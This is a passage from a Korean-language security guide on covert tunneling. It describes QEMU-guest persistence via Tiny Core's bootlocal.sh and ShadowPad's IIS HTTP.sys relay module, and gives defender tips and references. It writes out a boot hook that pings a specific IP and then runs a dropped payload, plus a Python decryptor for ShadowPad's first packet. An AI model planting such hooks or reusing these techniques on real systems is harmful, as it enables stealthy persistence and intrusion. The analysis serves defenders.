인용된 사건 보고서에는 상태 비저장 Tiny Core 게스트에서 `/opt/bootlocal.sh` 및 `/opt/filetool.lst`를 통한 지속성 확보가 설명되어 있습니다:<sup>[[1]](#references)</sup>

1. 페이로드를 `/opt/123.out`에 배치  
2. 다음을 `/opt/bootlocal.sh`에 추가:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. 페이로드가 종료 시 `mydata.tgz`에 포함되도록 `/opt/filetool.lst`에 `home/tc`와 `opt`를 추가합니다.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>텔레메트리 고려 사항

• 호스트에는 여전히 QEMU 프로세스, qcow2 이미지, 호스트에서 전달되는 모든 리스너가 노출됩니다.
• 호스트만 대상으로 하는 프로세스 검사는 게스트 프로세스를 검사하지 않을 수 있지만, 가상화가 항상 탐지를 회피하게 해 주는 것은 아닙니다. 네트워크, QEMU 및 이미지 텔레메트리로 여전히 드러날 수 있습니다.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>방어자 팁

• 사용자가 쓰기 가능한 경로에서 **예상치 못한 QEMU/VirtualBox/KVM 바이너리**를 탐지하도록 경보를 설정합니다.  
• `qemu-system*.exe`에서 시작되는 아웃바운드 연결을 차단합니다.  
• QEMU 실행 직후 바인딩되는 드물게 사용하는 수신 포트(2222, 10022 등)를 찾아 조사합니다.

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>`HttpAddUrl`을 통한 IIS/HTTP.sys 릴레이 노드(ShadowPad)

Check Point는 ShadowPad의 IIS 모듈이 `HttpAddUrl`을 통해 URL 접두사를 바인딩하여 침해된 경계 웹 서버를 백도어 및 릴레이 노드로 전환한다고 설명합니다.<sup>[[3]](#references)</sup>

같은 보고서는 아래에 요약한 기본값, 와일드카드 리스너, 패킷 복호화, 릴레이 큐 및 디버그 텔레메트리를 자세히 설명합니다.<sup>[[3]](#references)</sup>

* **구성 기본값** – 모듈의 JSON 구성이 값을 생략하면 그럴듯한 IIS 기본값(`Server: Microsoft-IIS/10.0`, `DocumentRoot: C:\inetpub\wwwroot`, `ErrorPage: C:\inetpub\custerr\en-US\404.htm`)으로 대체됩니다. 따라서 정상 트래픽에는 올바른 브랜딩이 적용된 IIS 응답이 제공됩니다.
* **와일드카드 가로채기** – 운영자는 세미콜론으로 구분된 URL 접두사 목록(호스트와 경로의 와일드카드)을 제공합니다. 모듈은 각 항목에 대해 `HttpAddUrl`을 호출하므로 HTTP.sys는 일치하는 요청을 악성 핸들러로 라우팅하고, 일치하지 않는 요청은 일반 IIS 동작으로 처리됩니다.
* **암호화된 첫 패킷** – 요청 본문의 처음 두 바이트에는 사용자 지정 32비트 PRNG의 시드가 담깁니다. 프로토콜을 파싱하기 전에 이후의 각 바이트를 생성된 키스트림과 XOR합니다:

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **릴레이 오케스트레이션** – 이 모듈은 두 개의 목록, 즉 “서버”(업스트림 노드)와 “클라이언트”(다운스트림 임플란트)를 관리합니다. 약 30초 이내에 하트비트가 도착하지 않으면 항목을 목록에서 제거합니다. 두 목록이 모두 비어 있지 않으면 첫 번째 정상 서버와 첫 번째 정상 클라이언트를 연결하고, 한쪽에서 연결을 종료할 때까지 두 소켓 간에 바이트를 그대로 전달합니다.
* **디버그 텔레메트리** – 선택적 로깅은 각 연결에 대해 소스 IP, 대상 IP, 총 전달 바이트 수를 기록합니다. 조사관들은 이 흔적을 이용해 여러 피해자에 걸친 ShadowPad 메시를 재구성했습니다.

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>함께 살펴볼 다른 도구

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [그림자 속에 숨기: QEMU 가상화를 통한 은밀한 터널](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [체크포인트 리서치 – ToolShell 이전: Storm-2603의 과거 랜섬웨어 공격 살펴보기](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – 잉크 드래곤 내부: 은밀한 공격 작전의 릴레이 네트워크와 내부 동작 공개](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM README](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap 참조 가이드: 방화벽/IDS 제한 우회](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD ssh 매뉴얼](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_config 매뉴얼](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6 릴리스 노트](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle README](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit: Metasploit에서 피벗하기](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Metasploit socks_proxy 모듈 문서](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Metasploit autoroute 모듈 문서](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike: SOCKS 프록시](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike: 역방향 포트 포워딩](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg README](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel README](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng 빠른 시작](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng 리스너](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng 로컬호스트](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot README](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat 매뉴얼](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plink 매뉴얼](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY 명령줄 옵션](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh 인터페이스 portproxy 명령](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP README](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Proxifier 문서](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifier 프록시화 규칙](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7 매뉴얼](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP README](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine README](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 README](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell README](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng README](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035: 도메인 이름 - 구현 및 명세](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng README](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok 에이전트 CLI](https://ngrok.com/docs/agent/cli)
- [40] [ngrok 웹 검사 인터페이스](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok 가상 호스트](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok 에이전트 구성 v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Cloudflare Tunnel 개요](https://developers.cloudflare.com/tunnel/)
- [44] [Cloudflare Tunnel 원본 매개변수](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Cloudflare Tunnel 설정](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Cloudflare Tunnel 구성 파일](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Cloudflare Tunnel 실행 매개변수](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp 개념](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
- [50] [frp SSH 터널 게이트웨이](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMU 네트워킹 문서](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [NetSPI BOFScale 소스 저장소](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale: BOF-PE에서 시작하는 CDN 전면 Tailnet](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Dev Tunnels CLI 명령](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT: GhostContainer 및 터널링](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linux 백도어, 공개 STUN 인프라 악용](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - NAT 세션 순회 유틸리티(STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - 유니캐스트 UDP의 NAT 동작 요구사항](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat README](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine 악성코드, Tailscale의 tailcat을 사용해 네트워크 탐지 회피](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack README](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil 구성: 피어에 연결하기](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil FAQ: 익명성 및 피어링](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research: Yggdrasil 기능이 적용된 MythicRatatoskr 백도어](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [체크 포인트 리서치 - 빛나는 것이 모두 금은 아니다](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
